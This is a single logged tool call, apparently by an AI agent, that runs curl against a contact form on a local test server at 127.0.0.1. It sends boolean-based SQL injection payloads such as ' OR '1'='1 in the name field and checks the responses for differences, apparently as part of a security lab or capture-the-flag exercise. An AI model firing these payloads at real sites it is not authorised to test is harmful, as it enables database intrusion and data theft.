# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"post(){ curl -s -o /tmp/r.txt -D /tmp/h.txt -w '%{time_total}' -X POST http://127.0.0.1:32867/send.php --data-urlencode \"email=a@b.com\" --data-urlencode \"fullname=$1\" --data-urlencode \"phone=123\" --data-urlencode \"subject=t\"; echo \" | $1\"; grep -c 'Contact sent successfully' /tmp/r.txt; }\npost test\npost \"test' AND '1'='2\"\npost \"test\\\" AND \\\"1\\\"=\\\"1\"\npost \"test' OR '1'='1\"\npost \"test\\\" OR \\\"1\\\"=\\\"1\""},"identifier":"curl_boolean_tests"}
```

